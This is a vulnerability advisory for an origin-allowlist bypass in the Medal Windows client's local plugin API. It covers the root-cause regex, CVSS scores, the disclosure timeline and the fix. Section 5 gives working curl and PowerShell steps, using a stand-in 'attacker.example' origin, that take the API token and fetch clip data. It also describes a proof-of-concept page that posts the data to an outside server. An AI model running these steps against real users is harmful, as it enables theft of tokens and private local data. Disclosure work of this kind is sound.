# Medal Desktop Client for Windows: Origin Allowlist Bypass in Local Plugin API Exposes API Token and Local Clip Data

| | |
|---|---|
| **Vendor** | Medal (medal.tv) |
| **Product** | Medal Desktop Client for Windows (x64) |
| **Confirmed affected** | 2651.753.1 |
| **Fixed** | 2652.761.1 |
| **Component** | Local plugin HTTP API, `http://127.0.0.1:26905` (port range 26905-26914) |
| **Weakness** | CWE-942: Permissive Cross-domain Security Policy with Untrusted Domains |
| **CVSS v3.1** | 4.3 Medium, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N` |
| **CVSS v4.0** | 5.1 Medium, `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:A/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` |
| **Reporter / credit** | Pakin Kornthamonphokin |
| **Vendor status** | Reported 17 December 2026, acknowledged, fix publicly released |
| **CVE** | Pending |

## 1. Summary

The Medal desktop client runs an HTTP API on the loopback interface. It is intended for FiveM in-game browser (NUI) pages, whose origins have the form `https://cfx-nui-<resource>`.

The regular expression that validates the `Origin` header also accepts dots. Public domain names such as `https://cfx-nui-poc.ph-template.workers.dev` therefore pass the check. An attacker can host a page on such a domain. When a logged-in Medal user opens it and any browser local-network permission is granted, the page can obtain the API token from `/health` and use it to read recent clip metadata, local file paths and clip thumbnail images, including for clips that have no remote ID.

### Proposed CVE description

> Medal Desktop Client for Windows version 2651.753.1 contains an origin validation flaw in its local plugin HTTP API that allows remote attackers to bypass the Origin allowlist by hosting a page on a public domain whose hostname begins with "cfx-nui-". When a logged-in user visits the page and grants any browser prompt for local network access, attackers can retrieve the API token from the /health endpoint and read recent clip metadata, local file paths, and clip thumbnail images. The issue is fixed in version 2652.761.1.

## 2. Root cause

The code below is from `main.min.js`, line 318, in version 2651.753.1.

```js
Y6 = /^https:\/\/cfx-nui-[\w.-]+$/;

function lP(e) {
  const t = e.headers.origin;
  return t
    ? Y6.test(t)
      ? {
          "access-control-allow-origin": t,
          "access-control-allow-credentials": "false",
          "access-control-allow-private-network": "true",
        }
      : {}
    : {};
}
```

The character class `[\w.-]` permits dots, so the pattern is not limited to single-label FiveM resource hosts:

| Origin | Result of the pattern |
|---|---|
| `https://cfx-nui-myresource` (intended use) | Accepted |
| `https://evil.example` | Rejected |
| `https://cfx-nui-x.attacker.example` | **Accepted** |
| `https://cfx-nui-poc.ph-template.workers.dev` | **Accepted** |

For an accepted origin, the server reflects the origin in `Access-Control-Allow-Origin`, which lets the page read the response.

The `/health` handler also returns the per-launch API token without prior authentication. The Origin check is therefore the only barrier between a web page and the token:

```js
if (r.pathname === "/health") {
  Ao(t, 200, { status: "ok", app: "medal", loggedIn: !!j.userId, token: IO }, e);
  return;
}
```

## 3. Attack requirements

- The victim is running an affected Medal client and is logged in.
- The victim opens a page on an attacker-controlled HTTPS domain whose hostname starts with `cfx-nui-`. A free subdomain is sufficient.
- In browsers that enforce Local Network Access, the victim must allow the request. Chrome introduced this prompt in version 142. The prompt seen in testing read "Access other apps and services on this device".

No Medal account or prior access to the victim's machine is required. The browser prompt is an additional condition and is reflected in the scores as user interaction. It does not correct the flaw, because the Medal API itself identifies the attacker's site as a trusted FiveM origin.

## 4. Impact

**Demonstrated in testing**

- Disclosure of the per-launch local API token.
- Disclosure of recent clip metadata: identifiers, category, creation time and full local thumbnail paths, such as `J:\medal\Thumbnails\...`. The returned entries included clips with `remoteId: null`.
- Disclosure of a clip thumbnail image and its transfer to an external server.

**Identified in code but not tested**

- `POST /session`, which modifies the `fivemSession` data attached to future clips, and `POST /report`, which submits a report to the Medal backend as the logged-in user, accept the same token. These requests were deliberately not sent, to avoid creating data on the vendor's backend. They are not included in the scores. If the integrity impact is accepted, the CVSS v3.1 score becomes 5.4 (`C:L/I:L`).

Access to full clip video files and code execution were not demonstrated and are not claimed.

## 5. Reproduction

All testing was performed on the reporter's own machine and account.

### 5.1 Direct requests

Start Medal 2651.753.1, log in, and make sure at least one clip exists. Run the following in PowerShell.

1. An unrelated origin is rejected:

```powershell
curl.exe -i -H "Origin: https://evil.example" "http://127.0.0.1:26905/health"
```

```http
HTTP/1.1 403 Forbidden

{"error":"origin_not_allowed"}
```

2. A public domain with the `cfx-nui-` prefix is accepted and receives the token:

```powershell
curl.exe -i -H "Origin: https://cfx-nui-x.attacker.example" "http://127.0.0.1:26905/health"
```

```http
HTTP/1.1 200 OK
access-control-allow-origin: https://cfx-nui-x.attacker.example
access-control-allow-private-network: true

{"status":"ok","app":"medal","loggedIn":true,"token":"<redacted>"}
```

3. The token gives access to clip data and a thumbnail:

```powershell
$BASE   = "http://127.0.0.1:26905"
$ORIGIN = "https://cfx-nui-x.attacker.example"
$TOKEN  = (curl.exe -s -H "Origin: $ORIGIN" "$BASE/health" | ConvertFrom-Json).token

# Recent clips. Copy a "localId" value from the output.
curl.exe -si -H "Origin: $ORIGIN" "$BASE/clips/recent?token=$TOKEN"

# Thumbnail for that clip
$ID = "<localId>"
curl.exe -s -D - -o "$env:TEMP\thumb.jpg" -H "Origin: $ORIGIN" "$BASE/clips/$ID/thumbnail?token=$TOKEN"
```

In testing, the thumbnail request returned `200 OK` with `content-type: image/jpeg` and a 23,241-byte image.

![Figure 1. Clip metadata and a thumbnail returned to a cfx-nui- origin on a public domain.](evidence/01-curl-token-clips-thumbnail.png)

### 5.2 From a public website in Chrome

The same sequence was run from a page at `https://cfx-nui-poc.ph-template.workers.dev/`, controlled by the reporter.

1. With Medal running and logged in, open the page in Chrome and select **Run Full PoC**.
2. Select **Allow** at the local network prompt.
3. The page requests `/health`, `/clips/recent` and a clip thumbnail from `127.0.0.1:26905`, displays the results, and posts them to its own server at `/collect`.
4. The server confirms receipt.

![Figure 2. Chrome prompt shown before the page can reach the local API.](evidence/02-chrome-permission-prompt.png)

![Figure 3. Clip data and thumbnail read by the public page, with receipt confirmed by the server.](evidence/03-browser-poc-result.png)

![Figure 4. Server log from a separate run. It received four clip records and a 23,241-byte JPEG.](evidence/04-server-side-receipt.png)

Client IP addresses are redacted in the figures. A screen recording (`poc.mp4`) is available.

## 6. Fix verification

With version 2652.761.1, a `/health` request carrying the previously accepted PoC origin is rejected, and no token is returned (23 December 2026, 17:34:30 GMT):

```powershell
curl.exe -i -H "Origin: https://cfx-nui-poc.ph-template.workers.dev" http://127.0.0.1:26905/health
```

```http
HTTP/1.1 403 Forbidden

{"error":"origin_not_allowed"}
```

![Figure 5. PoC origin rejected at /health after updating.](evidence/05-fixed-version-403.png)

This is the same response that the affected version gave to an unrelated origin. The code change in the fixed version was not reviewed.

Only 2651.753.1 was confirmed vulnerable. Earlier versions were not tested, and the version that introduced the flaw is not known.

## 7. Remediation

Users should update to 2652.761.1 or later.

The measures recommended to the vendor were:

1. Remove the dot from the allowlist pattern, for example `/^https:\/\/cfx-nui-[A-Za-z0-9_-]+$/`, so that public domain names cannot match.
2. Stop returning the API token from the unauthenticated `/health` endpoint.

## 8. Disclosure timeline

| Date | Event |
|---|---|
| 16 Dec 2026 | Vendor confirmed by email that the desktop client is in scope for its disclosure policy, and that it does not assign CVE IDs itself. |
| 17 Dec 2026 | Full report, screenshots and recording sent to the vendor's security contact. |
| 18 Dec 2026 | Vendor acknowledged the report and forwarded it for a fix. |
| 21 Dec 2026 | Vendor stated that the fix had shipped but was not yet publicly released. It asked for public disclosure to be held for a couple of weeks, and agreed to disclosure once the fix is live. The reporter agreed. |
| 23 Dec 2026 | Reporter confirmed that the fix is publicly released and observed `/health` rejecting the PoC origin in version 2652.761.1. |

The vendor's condition for disclosure, that the fix is live, has been met.

## 9. References

- Vendor security policy: <https://medal.tv/security>
- Vendor changelog: <https://medal.tv/changelog>
- CWE-942: <https://cwe.mitre.org/data/definitions/942.html>
- Chrome Local Network Access: <https://developer.chrome.com/blog/local-network-access>
